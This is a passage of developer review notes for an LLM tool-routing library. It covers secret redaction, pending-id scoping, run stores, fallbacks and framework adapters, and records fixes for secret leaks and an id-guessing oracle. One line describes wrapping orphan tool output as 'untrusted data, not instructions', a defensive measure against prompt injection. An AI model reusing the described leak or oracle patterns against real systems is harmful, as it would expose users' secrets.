  observation hides" fixed in `runs._stored_call`. → `Decision._call_record_arguments` falls back to the call itself
  only with both `context` and `catalog` (or the decision's record view); else `None`, and `to_observation` raises
  `UsageError` naming both. Test:
  `tests/adapters/test_mcp.py::test_the_observation_of_a_viewless_call_from_context_alone_is_refused`.
- §6.4 echoes are read from the real arguments (2026-12-09, review of op2/integrate, round 4; on main for router-built
  calls): echo detection (`Observation.echoes`, `repeats`, `only_echoes`, `vouches`) read the observation's recorded
  `arguments`, which hide every profile secret, also as a whole token inside an LLM-written value (`scrub`;
  `MIN_SECRET_TEXT` is 3, so a CVV counts). With the profile's CVV `777`, `get_order_details(order_id=
  "credit_card_777")` was recorded `{"order_id": "credit_card_‹secret›"}`; the trusted tool's echo `credit_card_777`
  matched no echo, the lookup vouched, and `Router.check` grounded `refund_order(payment_method_id="credit_card_777")`
  (`C2.check.grounded`; `C1.check.ungrounded` without the CVV). Every route that records from a `ToolCall` did it:
  the router-built call's `redacted_arguments`, `Agent._recorded_arguments`, `Decision._call_record_arguments`; a
  `role: tool` message (`Context.all_observations`) records the raw arguments and was not affected, so the two routes
  disagreed on the same evidence. → The record is unchanged; echoes are detected against the call's real arguments,
  which `Agent._execute` and `adapters.mcp.to_observation` hold on the observation in memory
  (`Observation._real_echoes`, set by `context._with_call_arguments`; never dumped, documented or stored, so no record
  gains a value). An observation without them (read back from a run store or a dump) whose record hides a part of a
  value (a string or key holding the marker and more) vouches for nothing and repeats whatever it holds
  (`Observation._masked`): what the call was made with is not known. One whose record hides a whole value does too
  (round 5, below). Tests:
  `tests/loop/test_agent.py::test_execute_echo_of_an_argument_holding_a_profile_secret_never_vouches`,
  `tests/adapters/test_mcp.py::test_a_lookup_echoing_an_argument_that_holds_a_profile_secret_never_vouches`.
- §6.4 a read-back record hiding a whole value vouches for nothing (2026-12-09, review of op2/integrate, round 5;
  also on main): round 4 masked an observation read back without the real arguments only when its record hid a
  *part* of a value, and read one hiding only whole values (`{"card": "‹secret›"}`) as before, as if a whole marker
  were always a secret slot whose value the LLM did not write. It may be what the LLM wrote into a catalog secret
  slot, or an LLM-written argument equal to a profile secret (`order_id="777"` with the CVV `777`, recorded
  `{"order_id": "‹secret›"}`). The Agent that ran the call held the real arguments and got `C1.check.ungrounded` for
  `refund_order(payment_method_id=<that value>)` after a trusted lookup that only echoed it; the same observation
  restored from a run (`runs.observation_from_document`) or replayed from the ledger to another Agent sharing the
  store vouched, and the refund was grounded (`C2.check.grounded`). → An observation without the real arguments
  whose record holds the marker anywhere, whole or beside other text, vouches for nothing and repeats whatever it
  holds (`context._hides_a_value`). A trusted lookup with a secret slot that found real data no longer vouches for it
  once read back from a store; the Agent that ran it still does. Test:
  `tests/loop/test_agent.py::test_a_read_back_echo_of_an_argument_its_record_hides_whole_never_vouches`.
- §6.5 a cancelled waiter cancels only itself (2026-12-09, review of op2/integrate, round 4; the mechanism on main
  too): a coroutine waiting for a claim (`key:<K>`, `resume:<P>`) another flow of the same Agent held waited on
  `asyncio.wrap_future(claim)`; cancelling that wrapper (a client gone) cancelled the holder's claim future too. Every
  other waiter woke with `CancelledError` while the holder still ran, and the holder's `_release` raised
  `InvalidStateError` from `set_result` after its executor had run and `finish_execution` had recorded it, in place
  of its result: `_results` was never written, and with the run store's claim already spent a retry was
  `PendingSpentError` on every Agent, so the result of a step that ran could never be replayed (200 gathered
  iterations: 45 to 51 such losses). → `_aperform` waits on `asyncio.shield(asyncio.wrap_future(claim))`, and
  `_release` sets the result only on a claim that is not cancelled (`set_running_or_notify_cancel`). Nothing ran
  twice before or after. Tests:
  `tests/loop/test_run_store.py::test_a_cancelled_waiter_leaves_the_holders_claim_and_the_other_waiters_alone`,
  `tests/loop/test_run_store.py::test_a_resume_whose_key_waiter_is_cancelled_keeps_its_result`.
- §6.5 an in-memory tombstone outlives its card (2026-12-09, review of op2/integrate, round 4; amends "§6.5 a run
  claimed from a shared in-memory store never resumes again"): tombstones were evicted by count, so once
  `taken_max` newer ids were claimed a young tombstone was dropped, `claim_run` returned `None`, and an Agent whose
  router still held the card (alive for `PENDING_TTL`, 15 minutes) rebuilt the run and ran the reply's call again,
  the defect the tombstone was added for. Each tombstone also kept the claimed run's base context (the caller's
  sources, profile and observations: 526 KB of 540 KB in the review's case), which `Agent._admit` never reads. → A
  tombstone records when it was laid (the store's monotonic clock) and is dropped over the cap only once it is older
  than `PENDING_TTL`, when no card of its run can be resumed; younger ones are kept over the cap (memory grows with
  the claims of the last 15 minutes rather than a run executing twice). The admission view keeps a placeholder
  `Context()` for `base`; it keeps the handle whole, its state's conversation included, since admission compares the
  whole handle (13 KB in the same case). Spent siblings stay whole, as a release puts them back. Tests:
  `tests/loop/test_run_store.py::test_a_tombstone_outlives_the_card_however_many_ids_are_claimed_after_it`,
  `tests/loop/test_run_store.py::test_a_claimed_runs_tombstone_keeps_no_conversation_or_context`.
- §6.5 a restored run stored again keeps its steps' arguments (2026-12-09, review of op2/integrate): `run_document`
  stored each step's call as `call.redacted()`, which holds no argument for a call without its record view, and every
  step call read back from the store is one. A restored run that paused again (a second clarify) stored its earlier
  steps with `arguments={}`; after the next restore they printed `0 argument(s) not shown` and `LoopResult.executed`
  showed `get_weather({})` for a call that read Zurich's weather. → A step call without its view is stored with its
  secret paths and every profile secret of the run's context the marker (`runs._stored_call`); one read back was
  stored redacted already, so a second store keeps what the first stored. A restored step call still prints
  `name(N argument(s) not shown)`. Tests: `tests/unit/test_runs_codec.py::test_a_restored_runs_steps_keep_their_arguments_when_it_is_stored_again`,
  `tests/unit/test_runs_codec.py::test_a_step_call_without_its_view_is_stored_without_a_profile_secret`,
  `tests/loop/test_run_store.py::test_a_restored_run_that_pauses_again_keeps_its_earlier_calls`.
- §6.5 a stored step call hides what its observation hides (2026-12-09, review of op2/integrate, round 3; amends
  the entry above): `runs._stored_call` built its redactor without the catalog (`Redactor.of(None, base)`), so a step
  call without its record view (a host router's hand-built or rebuilt call) was stored with a catalog-declared secret
  in clear when the slot's name is no secret name and its value comes from a nested profile field (`door` with
  `default_from: user.office.door`): the sealed row's `run.steps` held the door code, and so did the restored
  `LoopResult.executed`, while the observation of the same call in the same row hid it (`Agent._recorded_arguments`
  passes the router's catalog). → The pausing Agent sets `PausedRun.catalog` to its router's catalog (never stored;
  `None` after a restore until the next pause sets it), and `run_document` hides such a call with it, so a stored step
  call and its observation hide the same values. Tests:
  `tests/unit/test_runs_codec.py::test_a_step_call_without_its_view_hides_a_catalog_declared_secret`,
  `tests/loop/test_run_store.py::test_the_pausing_agent_hands_its_routers_catalog_to_the_store`.
- §6.4 a foreign run keeps its own entity store when it pauses again (2026-12-09, review of op2/integrate; amends
  "§6.4 a restored run's entities stay in the run"): a run another Agent paused, resumed in Agent two and paused
  there again, is two's run by its token; once two dropped its live object (`LIVE_MAX`), its next resume took the
  "own run" branch, ran with two's Agent-wide store (which other scopes' runs read) and never merged its snapshot. →
  The stored run says whether it had its own entity store (`own_entities`, a required boolean of the run body;
  `PausedRun.own_entities`), and a restored run that had one resumes with one built from its snapshot in that branch
  too. Tests: `tests/loop/test_run_store.py::test_a_foreign_run_keeps_its_own_entity_store_after_its_live_object_is_dropped`
  (also over SQLite), `tests/unit/test_runs_codec.py::test_a_run_with_its_own_entity_store_is_stored_as_such`.

### Extra sources (§4.4)

- §3.2 / §4.4 naming: an inline `x-jev.source` object resolves to a registered source named by its `name` key,
  else `tool:<tool>` (`ToolSource`'s default) or `mcp:<uri template>` (`MCPResources`'s default). This needed a
  small additive core change: `SlotSpec.source_names` now names source objects through
  `jevtools.spec.models.source_spec_name` instead of skipping them.
- ToolSource: `items` defaults to `$[*]`; the supported JSONPath subset is `$ .k ['k'] ["k"] [n] [*] .*`
  (anything else is a `ValueError`); scalar rows become `{"value": x}`; the key defaults to `id` (`value` for
  scalar rows) and rows without a key are dropped; everything else is `Registry` behaviour over the rows. The item
  noun is the tool name without its leading verb (`list_contacts` → `contact`). MCP results use
  `structuredContent`, else their text (parsed as JSON when it is JSON). No caller, an exception or `isError` →
  no rows and `last_error` (fail closed). The `Agent` binds unbound `ToolSource`s of its context to its executors
  and refreshes stale sources (`refresh`/`arefresh`) before every step.
- MCPResources: duck-typed session; `resources/list` paginated (≤ 20 pages; `params=PaginatedRequestParams` for
  current SDKs, `cursor=` for older ones, a plain mapping without the `mcp` package); `resources/templates/list`;
  `completion/complete` (empty prefix, one call) expands a single-variable `uri_template`. A final `{var}` of a
  template may span path segments, both when matching listed URIs and when expanding completion values, because
  servers list nested `file:///{path}` resources unescaped. Label: the URI when ≤ 64 characters, else the
  title/name; description `title: description (mime)`; `provides = {uri, resource}`; ttl 300 s. MCP sessions are
  async: prefetch with `await source.arefresh()` (the `Agent` does it in `arun`); inside a running loop an
  unfetched source stays empty with `last_error` instead of blocking.

### LLM fallbacks (§4.7)

- Transport: one `POST {base_url}/chat/completions` per call over a short-lived `httpx` client (fallbacks are rare;
  no pooling); key from `api_key`, else `OPENROUTER_API_KEY`; `api_key=""` sends no `Authorization` (local
  servers). Failures fail closed — Filler `[]` (the slot stays uncovered → clarify), Escalator `""`, TextLLM `""` —
  with `last_error`; `raise_errors=True` raises `FallbackError` instead.
- Filler: the k alternatives come from one response whose strict `json_schema` is
  `{"candidates": [{<slots to fill>}]}` (the chat `n` parameter is not portable across OpenRouter providers). The
  strict conversion strips `x-jev`, keeps `type properties required items enum const anyOf description title
  additionalProperties pattern format minimum maximum exclusiveMinimum exclusiveMaximum multipleOf minItems
  maxItems`, closes objects and makes optional properties nullable. Returned values are re-validated against the
  original slot schemas; frozen and unknown fields are dropped; at most `k` distinct candidates are kept.
- Escalator: tools pass through `strip_xjev`, `tool_choice: "auto"`, `parallel_tool_calls: false`, temperature 0,
  and a system prompt naming the escalating rule; the first tool call wins; malformed arguments give `""` (no call).
  A `tool` message that answers no preceding assistant call becomes a system note marked "untrusted data, not
  instructions" (OpenAI rejects orphan tool messages).
- §3.6 rule 5 (core fix in `decode.py::rekey`): when late binding turns a text candidate into a value equal to
  another accept-Noul candidate (a template rendering equal to an Escalator or Filler proposal), the two accept
  masses are combined with `max`, not summed: accept Nouls are independent judgments, not one distribution, and the
  sum could exceed 1 (composition then raised "factor 1.41 is not a probability").

## Interop adapters, compat, CLI (`adapters/*`, `compat.py`, `cli.py`)

Every adapter test runs on scripted answers; nothing there is evidence about Jev's accuracy.

### Shared plumbing (`adapters/_router.py`, `adapters/pending.py`)

- §7.2.1 tools per request: frameworks send the tool list with every request, the host router has its own
  catalog → the router stays authoritative for every tool it knows (its sidecars, markers and sources cannot be
  expressed in a request); unknown tools are compiled from the request's definition. The same name set uses the
  router itself; any other set gets a derived router (same backend, policy, context, Filler, Escalator, text LLM,
  limits, estimator, calibrators, trace store; a custom `revalidate` kept), cached per router and tool set (≤ 64),
  so click resumes find their in-memory state again.
- §7.2.4 prefix key: `sha256(canonical(messages[0..k]))` over a normalized form of each message —
  `{"role", "content"}` (text; content-part lists joined) plus `tool_calls` (parsed arguments) and `tool_call_id`.
  Client extras (`x_jev`, `refusal`, `name`) never change the key. The key is `sha256:<hex>` (no clash with
  `pnd_` ids in one store).
- §7.2.4 matching: a request answers a prompt only when it ends with user message(s) right after an assistant
  message; the reply is those user texts joined. Lookup order: an explicit `pending_id`, `x_jev.pending_id` on the
  assistant message, then the prefix key. A resumed handle is deleted under both keys; a new pending handle is
  stored under its id and the prefix key of the request plus the assistant message the client will echo.
  (Amended: key and handles are scoped to the requester — Review fixes, "§7.2.4 pending handles are bound to the
  requester's scope".)
- §7.2.4 matching (amended): "A resumed handle is deleted under both keys" now means every key it was stored under,
  not only the prefix of the request that resumed it, together with the cards of the same requester reachable from
  those keys or from the request's (a twin card of the same conversation asked twice). The reply claims the handle
  and deletes it before the resume runs (Proxy hardening and request limits, "§7.2.4 consumed pending cards" and
  "§7.2.4 concurrent replies to one card"). A twin whose ask was still deciding when the reply consumed the card is
  not stored ("§7.2.4 late twins").
- §7.2.4 stores: `InMemoryPendingStore` expires an entry at `min(pending.expires_at, put + ttl)` (ttl 15 min),
  evicts oldest beyond 10,000 keys, and is thread-safe. Adapters default to one store per router
  (`default_store(router)`); `openai.complete` without a router uses one module-level store (each call builds a
  fresh router, so a reply is safely re-compiled by `Router.resume`, which the core already does for a pending
  without live state).
- §7.2.4 SharedCards.claim refusals (2026-12-08): `KeyError` → `PendingClaimedError` (being resumed; `sibling` when
  another card of the call is) and `PendingSpentError`. The store refuses a spent id before the resuming router can
  check the scope of a str id it never held (`_refuse_scope` returns early for an unknown id), and its message named
  the live card that replaced it, which may be another requester's → `SharedCards.claim` names no live card;
  `Router._claimed` re-raises with the live card's id in the message only when `_refuse_scope` checked the spent
  card's handle (a `Pending` was passed, or the id is in `router.pendings`). The live id is not an attribute (no
  `replaced_by`): it is no authorization, and a host must not resume it on its own. The claim-before-scope order
  itself (a foreign str id could briefly hold a `resuming` mark) is closed by "§7.2.4 a str id is checked before it
  is claimed": a str id the router never held now reaches the claim only when the store holds a card of it for the
  resuming requester, so a refusal by the store is one its owner gets.
- §7.2.4 a str id is checked before it is claimed (2026-12-09): `Router.resume`/`aresume` of a str id the router
  never held claimed it (`Router._claimed`: in `Router._resuming`, and with a `pending_store` a `resuming` mark through
  `SharedCards.claim`) before anything could check its scope, since `_refuse_scope` returned early for an id it held
  no handle of. Whoever knew or guessed another requester's pending id could hold that card's claim while the
  refusal ran (the owner's reply meanwhile was refused as being resumed) and read from the error type whether the
  card was spent (`PendingSpentError`) or being resumed (`PendingClaimedError`), where the outcome was otherwise
  `UnknownPendingError`. → `_refuse_scope` checks a str id before anything is claimed or marked. An id the router
  holds is checked as before. For one it never held, the router reads, without claiming (one `get`, inside the
  store's `atomic()`), the card its `pending_store` holds under the key the adapters store the resuming requester's
  cards under (`pending_key(id, scope)`, where `scope` is the router scope the resume runs in, as `decide_turn` passes a
  principal's, or else `pending_scope(router, context)`), and checks that card's handle as a held one
  (`Router._stored_card`). With no store, no card under that key (another requester's card lives under another key
  whatever its id), a mark, an expired card or one of another scope, the id is refused as an id never issued:
  `UnknownPendingError` with the same message (`unknown pending id (a N-character id)`) and no `pending_id`, and
  nothing is written to the store or the router's memory. Only then does the claim run, unchanged: one resume per id
  across routers, sibling refusal, the spent refusal (naming the live card only for a handle the router held or was
  passed), release on failure, and the adapters' late-twin rules (the adapters resume a `Pending` their own scoped
  lookup found, never a str id, so `decide_turn`, `openai.complete`'s module store, `SqlitePendingStore`,
  `InMemoryPendingStore` and the `jevtools serve` proxy path are unchanged). A str id found in the store still ends in
  `UnknownPendingError` after its claim when the store raises nothing, as before: the store's card is not made
  resumable by id (a host resumes the `Pending`). The check cannot go stale before the claim: the key is a hash of the
  scope and the id, `remember` writes only a card of that scope under it, and a pending id names one handle, so a card
  removed or replaced in between is still the same requester's. Consequences: a spent str id another worker raised,
  resumed on a router that holds no card of it, is refused as unknown where it was refused as spent (as a router
  without a store always refused its own spent ids); a guessed id is no longer an oracle. Residual: an id this router
  holds for another requester is still refused as `PendingScopeError` (the scope check of a held handle, unchanged),
  so a router says whether it holds an id; two requesters given one pending id by a router the scope did not reach
  (the `pending_key` caveat) share its marks, as before. Tests:
  `tests/adapters/test_pending_shared.py::test_another_requesters_str_id_is_refused_as_unknown_and_claims_nothing`,
  `::test_another_requesters_str_id_is_no_oracle_while_its_owner_resumes`,
  `::test_a_spent_id_from_another_worker_names_no_live_card` (now with the card stored),
  `::test_every_store_access_runs_inside_the_stores_atomic_section` (the read too),
  `tests/adapters/test_pending_sqlite.py::test_a_claim_refused_by_another_router_is_typed` (the bare id: now unknown),
  `tests/unit/test_integration_review_3.py::test_a_card_registered_after_the_first_scope_check_is_refused_on_the_handle_resumed`
  (the race it staged inside the claim is no longer reached),
  `tests/unit/test_critical_click.py::test_a_str_id_the_router_never_held_claims_nothing_in_its_memory`,
  `tests/property/test_pending_store.py::test_a_str_id_of_another_requesters_card_is_refused_as_unknown_and_writes_nothing`.

### OpenAI (`adapters/openai.py`)

- §3.10 `ChatCompletion`: `id = "chatcmpl-" + decision_id`, `created` from the trace's `created_at`,
  `usage.prompt_tokens = total_tokens = jev_input_tokens`, `completion_tokens = 0` (Jev generates nothing),
  `usage.x_jev = {jev_calls, jev_input_tokens, llm_calls, cost_usd, rounds, outcome}`. The message is
  `Decision.to_openai_message()` unchanged.
- §7.2.1 `wrap`: duck-typed (`client.chat.completions.create`); async clients are detected by `create` being a
  coroutine function (`is_async=` overrides; amended: Review fixes, "§7.2.1 async client detection"). The
  response is `openai.types.chat.ChatCompletion` when the SDK is importable (extra fields kept), else an `AttrDict`
  (dict with attribute access and `model_dump()`).
  `stream=True` yields two synthetic `chat.completion.chunk`s (the whole message, then finish reason + usage).
  `extra_body={"jevtools": {"context": {...}, "pending_id": ...}}`; context overrides are limited to
  `now, tz, locale, user, shareable, include_system, observations`; a mapping only narrows `shareable` (amended:
  "§7.2.4 request context overrides") (per-request `sources` rows are the proxy's job).
- §7.2.2: `tool_choice` goes to the router unchanged; `parallel_tool_calls` is accepted and ignored (DECISIONS.md).
  (Amended for resumed turns: Review fixes, "§7.2.2 `tool_choice` on a resumed turn".)
- §7.2.4 error mapping (`error_response(exc)`, `decision_error(decision)`); rows the table does not list: 404 →
  502 `jev_invalid_request` (wrong model/URL is a request problem); `BackendConfigError` (no key) → 502 `jev_auth`;
  `JevProtocolError` → 502 `jev_protocol_error`; anything else → 500 `jevtools_internal`. 429 has type
  `rate_limit_error`, code `jev_rate_limited`, `Retry-After` = ceil(seconds). Messages are redacted (bearer tokens,
  `sk-`/`or-`/`ts-` keys, `key=`/`token=` query values); auth errors never echo the upstream text. The router fails
  closed (P0) and records the backend error only as text, so `decision_error` reads the status back from
  `HTTP nnn` in the call records (none, or 5xx → `jev_unavailable`); `Retry-After` is not recoverable there.
  (Amended: Review fixes, "§7.2.4 proxy error mapping".)

### Anthropic, MCP

- §3.10 Anthropic: `to_message` is a Messages response (`msg_jev_<digest>`, `stop_reason` `tool_use`/`end_turn`,
  `usage.output_tokens = 0`, `x_jev` = the OpenAI message's). Converters: tools `{name, description,
  input_schema}` → OpenAI (server tools without `input_schema` rejected; tool-level `x-jev` kept); messages:
  `tool_result` blocks → `role: tool` (text blocks joined), `tool_use` → assistant `tool_calls` with canonical JSON
  arguments; `tool_choice` `auto/any/tool/none` → `auto/required/named/none`.
- §7.1 MCP: `call_decision` is async (a sync `call_tool` result is accepted) and refuses a decision without
  `tool_calls` (only `execute` reaches a server). `result_content` prefers `structuredContent`, else joins text
  blocks; `to_observation` builds the loop `Observation` (status `error` on `isError`). (Amended: Review fixes,
  "§7.1 / §6.5 one implementation of MCP result handling".)

### LangChain (`adapters/langchain.py`)

- §7.2.3 `config["configurable"]["jev_context"]` does not reach `_generate` in langchain-core 1.x →
  `invoke`/`ainvoke` are overridden to put it in a ContextVar; `_generate` also reads `ensure_config()` (LangGraph
  node configs). Precedence: `jev_context` kwarg > per-call config > the model's `context` > the router's.
- System messages are passed as `system` (the engine uses them only with `Context.include_system`).
- `tool_choice`: `None/auto` → auto, `any/True/required` → required, `none/False` → none, a bound tool name →
  named (an unbound name is an error). On execute the `AIMessage` content is `""`.
- `text_llm` is a LangChain chat model (`invoke`/`ainvoke`) answering abstain handoffs without text; the Router's
  own `TextLLM` protocol is unchanged.
- `confirm_node` interrupts with `{"kind": "jevtools", "outcome", "prompt", "pending_id", "decision_id"}`; the resume
  value is a string, `{"selection": id}` (sent as the option's text so it matches the click grammar exactly) or
  `{"reply": text}`. `needs_confirmation(state)` is the conditional-edge helper.
- §3.5.1 / §14 `confirm_node` shows the requester's card (2026-12-09, review of op2/integrate; on main too):
  `confirm_node` showed the human the metadata's prompt, `to_doc(redacted=True)`, a record in which a hidden secret is
  the marker, so for a card on a guessable profile secret the human typed (`Close ticket 4321`, `bank_pin=4321`) the
  interrupt read `ticket number ‹secret›?` beside a message reading `4321`: the requester oracle "§3.5.1 / §14 the
  requester sees no hidden value" forbids. A click on a menu option shown as `‹secret›` sent that text, which matched
  no option, so the same menu came back and that option could never be picked. → `to_ai_message` puts every card's
  requester prompt in `additional_kwargs["jev_prompt"]` (it held it only for a decision without its record view;
  `content` already holds the same text), and `confirm_node` shows its texts, by option id, in place of the
  metadata's. A message stripped of `additional_kwargs` keeps the metadata's texts except one not shown or holding the
  marker (the prompt text from `content`, a fixed option's fixed text, else `NOT_SHOWN`), and such an option is sent
  as its id, which the click grammar matches. The metadata is unchanged. Test:
  `tests/unit/test_secret_redaction.py::test_langchain_interrupt_of_a_router_built_card_is_the_requesters_card`.
  (Amended the same day by the entry below: the requester's card is no longer in the message.)
- §3.5.1 / §14 the requester's card stays out of the message (2026-12-09, review of op2/integrate, round 3; amends
  the entry above and "§3.10 / §14 a decision without its record view"): with every card's requester prompt in
  `additional_kwargs["jev_prompt"]` beside the record in `response_metadata`, the persisted `AIMessage` of the menu
  of `Close ticket 1180 or 4321` read option `pick:ticket:1` as `4321` in one field and `‹secret›` in the other
  (the `slots` alternatives too): checkpointers and tracing keep both, so the stored message told its reader which
  value is the operator's PIN, a reader of a trace that hides run inputs included. Before op2 a menu's message held no
  option text but the record's. The public `REQUESTER_PROMPT_KEY` also still said it was set only on rebuilt
  decisions. → `to_ai_message` writes no `additional_kwargs` (as on main) and keeps the requester's card in process
  memory instead (`jevtools.adapters._requester`, the newest `PROMPTS_MAX` = 4,096 cards by `(decision_id,
  pending_id)`, used only when its option ids are the record's); `confirm_node` shows it. In a process that does not
  hold it (another worker, a restart), the card is the record's with every text it hides replaced (the prompt text
  by `content`, a fixed option by its fixed text, else `NOT_SHOWN`), and a click on such an option is sent as its id,
  which the resume reads. `REQUESTER_PROMPT_KEY` is gone (it was never released). The same holds for Pydantic AI
  (pre-existing: its responses carried only the record view of a menu's options, so a host rendering them showed
  `1180 / ‹secret›` to a user who typed `1180 or 4321`, and a click sent as the text sent the marker):
  `jevtools.adapters.pydantic_ai.requester_prompt(response)` is the card as its requester sees it, from the same
  memory, and `option_reply(prompt, option_id)` the text a click sends; the response keeps the record only. Content
  still holds a card's requester text, as on main. Tests:
  `tests/unit/test_secret_redaction.py::test_a_persisted_langchain_menu_message_does_not_label_the_secret_the_requester_typed`,
  `tests/unit/test_secret_redaction.py::test_langchain_interrupt_of_a_router_built_card_is_the_requesters_card`,
  `tests/unit/test_secret_redaction.py::test_pydantic_ai_hosts_render_and_click_the_requesters_menu`.
- §3.5.1 / §14 a persisted interrupt labels no secret (2026-12-09, review of op2/integrate, round 4; amends the entry
  above): `confirm_node` interrupted with the requester's card, and LangGraph persists an interrupt's value in the
  thread's checkpoint (`pending_writes` `__interrupt__`) beside the message, so for the menu of `Close ticket 1180 or
  4321` the checkpoint read option `pick:ticket:1` as `4321` in the interrupt and as `‹secret›` in the message's
  record: the pairing the entry above removed from the message. → In the interrupt, a text the record shows as the
  marker is never the requester's (`_requester.requester_prompt(beside_record=True)`): it reads as in a process that
  does not hold the card (the prompt text from `content`, a fixed option's fixed text, else `NOT_SHOWN`), and a
  click on such an option is sent as its id, which the resume reads. Texts the record shows, or hides only for want
  of its record view (a rebuilt decision, which labels nothing), are still the requester's. A LangGraph host thus no
  longer shows the requester the text of a menu option holding a profile secret they typed; it shows `NOT_SHOWN`.
  `content`, the requester's card text, is unchanged (the user's own message in the same checkpoint names the values
  anyway). Pydantic AI's `requester_prompt` is a host call whose result is not persisted by the adapter, and is
  unchanged. Tests:
  `tests/unit/test_secret_redaction.py::test_a_langgraph_checkpoint_does_not_label_the_secret_the_requester_typed`,
  `tests/unit/test_secret_redaction.py::test_langchain_interrupt_of_a_router_built_card_is_the_requesters_card`.

### Pydantic AI (`adapters/pydantic_ai.py`)

- §7.2.5 output tools (`final_result`…) are declared `x-jev.risk: read` (returning the run's result has no side
  effect); otherwise the `final` verb falls to the fail-safe external tier and asks `authorized`.
- `tool_choice = required` when the agent disallows text and offers output tools, else `auto`.
- pydantic-ai rejects an empty text response → an abstain without text answers `ABSTAIN_TEXT` ("No tool applies to
  this request.", a fixed template, configurable), a finished loop (`done`, or `NO_TOOL` right after a tool result)
  answers with the last tool result (the receipt). A `text_model` receives the request without function tools.
- Non-tool `RetryPromptPart`s (output-validation feedback) are dropped: framework feedback is not the user's words.
  `provider_details["jev"]` holds the native decision; its `pending_id` is echoed as `x_jev` on conversion. It is a
  record: a host renders a card from `requester_prompt(response)` ("§3.5.1 / §14 the requester's card stays out of
  the message").

### compat (§7.4)

- `cookbook_policy()` gives read, write and external the read rule (W, execute 0.60, no confirm band, no gates) and
  turns probes off; the critical tier keeps its rule (never auto-executes uncertified). The tier change itself is
  `cookbook_hints(tools)` (`risk: read` per tool, a hints layer, so inline `x-jev.risk` still wins);
  `cookbook_catalog(tools)` compiles a catalog with those hints.
- `from_jev_fn`: the `@jev.fn` "signature" is its pydantic return model (the fields Jev decides); `inspect.unwrap`
  reaches the original function. `int` with `ge/le` → ordinal when author `levels` (≤ 11) are given or the name is
  graded (`priority`, `rating`… over ≤ 11 levels), else quantity with the integer grid in `x-jev.values` (≤ 252);
  `float` with `levels` → quantity with evenly spaced grid values labelled by the levels. The `levels` keyword is
  removed from the forwarded schema. A Jinja docstring contributes only the text before its first `{{`/`{%`.
  `JevFnTool(**args)` builds the model; `result(decision, proposed=False)` keeps `p` and runner-ups per field.

### CLI (§7.5)

- lint line: `name  what  stakes  STATUS  note`; statuses OK < WEAK < WARN < ERROR per line (the worst wins, notes
  joined). Exit 1 on any ERROR; `--strict` also on WARN/WEAK. ERROR: unknown `x-jev` keys (pre-scan of inline, MCP
  `_meta` and sidecar layers, so every offender is listed), a tool that does not compile (per-tool fallback so the
  others are still linted), a ref slot without a source, a ref source missing from `--sources`. WARN: fail-safe
  tier, missing tool/top-level parameter descriptions, a description not starting with an imperative verb (unless
  `x-jev.intent`), k > 120, description overlap ≥ 0.5. WEAK: generic span (row 18), content text without a Filler
  (`--filler`, or a declared fallback other than `fill`). `channels=` is shown for critical tools and declared
  allow-lists. `DESCRIPTIONS` lists every pair ≥ 0.5, else the most overlapping pair (token Jaccard, stopwords off).
  Counts and the identity-span ERROR changed: see "Remaining safety and usability fixes (2026-12-03)".
- Sources files: JSON/TOML/YAML `{"sources": [...]}`, a list, or `[sources.<name>]` tables of the source specs
  shared with `jevtools.toml` and evaluation contexts (`jevtools.sources.specs`, merge); the CLI spellings `kind`,
  `rows_file`, `paths`, `paths_file` are accepted there too. Entries without data are inference descriptors (lint).
- `verify --context`: a Context document. A `now` with only a fixed UTC offset now works in the core
  (`context.zone_of` reads the zone name `UTC±HH:MM` as a fixed offset), so no `tz` is required.
- `probe --backend <name>` maps a name to `auto(env={JEVTOOLS_BACKEND: name})`; `serve` calls
  `jevtools.serve.run(config=, host=, port=)`. A missing module or extra exits 2 with a clear message.
- `eval <dataset.jsonl>` (merge) runs `jevtools.eval.run_dataset` on the backend `--backend` names (as `probe`),
  prints the headline §11.2 metrics, writes the report with `--out`, and marks simulator/scripted runs as never
  evidence about Jev. `tune <report.json>` runs `jevtools.eval.tune` (`--alpha tier=x`, `--method cp|crc`,
  `--calibrate` or `--held-out`) and writes `policy.toml` (+ calibrators). `fixtures --update` (§9) is not built.
- §3.9 / §7.5 explain (2026-12-08): `cli.explain` moved to `jevtools.explain.explain_trace` (`cli.explain` stays
  an alias) so `Trace.explain()` and `Decision.explain()` share one renderer; `explain.py` is a leaf module (stdlib,
  `policy`, `redact`, `canonical`), so `decision.py` and `trace.py` both import it. `cli.load_trace` and
  `explain_trace` accept the same shapes through `trace_of` (a trace, a trace document, or a document with a `trace`
  key and no `trace_id`). For P-rule traces the text is byte-identical; check rules `C1`–`C6` get an explanatory line
  too. `Decision.explain` with a trace and the policy it names prints exactly `jevtools explain --policy`; without a
  matching policy the thresholds line is the decision's own record (`thresholds (tier, as decided): …`, no
  hysteresis, which the record does not carry); without a trace the recorded thresholds always, and a given policy's
  only as an unchecked second line (a decision records no policy version to check it against).

## Evaluation harness and proxy (`eval/*`, `serve/*`)

Numbers from offline backends (ScriptedBackend, LexicalSimulator) test the harness; they are never evidence about Jev.

### Dataset and scoring (§11.1, §11.2)

- §11.1 match modes: an argument listed in `args` defaults to `exact`, one listed in `accepted` to `accepted_set`
  (the `args` value is accepted too); arguments the label does not mention are **ignored** (labels may be partial).
  A checked argument the call omits is a mismatch. Values compare on canonical JSON (`45 == 45.0`, NFC strings).
  `gold.tool = null` matches exactly when no call is proposed.
- §11.1 files: `context`/`catalog` paths resolve against the JSONL file's directory; a context document holds
  `now/tz/locale/user/shareable/include_system` and `sources` in the proxy's source-spec format
  (`jevtools.sources.specs.build_sources`), so datasets, `jevtools.toml` and CLI sources files describe sources the
  same way. (Amended: Review fixes, "§11.1 source paths inside a context file".)
- Correctness: `correct = outcome ∈ outcomes_ok ∧ (call is gold ∨ outcome ∉ {execute, confirm})`. `exact_match` is
  the share of *proposed* calls equal to gold (outcome-independent); `accuracy` is the share of correct decisions.
- Wrong execution: an execution is wrong unless the call is gold **and** gold allows `execute`
  (`wrong_if_executed`). The tuner uses the same flag, so labellers must list `execute` wherever running the call
  unasked would be acceptable (a critical-tier label of `["confirm"]` can never certify auto-execution).
- §11.2 stage attribution, first match wins: `backend` (P0) → `plan` (gold tool never speculated) → `extractor`
  (a checked gold value in no pool of the gold tool) → `policy` (the proposed call is gold, the outcome is not
  allowed) → `model` (tool top ≠ gold, or an elected value ≠ gold). `error` records a harness exception.
- Pool coverage/recall@K: options are sent in canonical (casefold) order, so the retrieval rank comes from the
  candidate provenance (`prov.rank`, else `prov.score` descending, ties in sent order). Text candidates with late
  `⟨…⟩` placeholders match gold with the placeholders read as wildcards. A list gold needs every element; a gold
